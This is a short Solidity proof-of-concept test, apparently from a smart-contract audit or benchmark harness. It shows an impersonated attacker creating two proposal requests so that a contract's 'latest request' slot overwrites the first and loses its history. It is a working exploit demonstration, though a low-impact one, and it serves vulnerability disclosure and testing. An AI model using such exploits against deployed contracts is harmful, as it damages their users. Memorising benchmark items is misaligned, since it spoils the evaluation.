// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.startPrank(attacker);

        // First valid proposal request for project A
        bytes32 projA = keccak256("projectA");
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(
            projA, "base64RecParamA", "https://serverA"
        );
        require(reqA != bytes32(0), "reqA zero");

        // Second valid proposal request for project B (different project)
        bytes32 projB = keccak256("projectB");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(
            projB, "base64RecParamB", "https://serverB"
        );
        require(reqB != bytes32(0), "reqB zero");

        vm.stopPrank();

        // The latest slot now points only to reqB; reqA is no longer retrievable
        // through the latest getter, demonstrating the overwrite / history loss.
        bytes32 latest = blueprint.getLatestProposalRequestID(attacker);
        assertEq(latest, reqB, "latest slot not overwritten by second request");
        assertTrue(latest != reqA, "first request still retrievable via latest slot");
    }
}
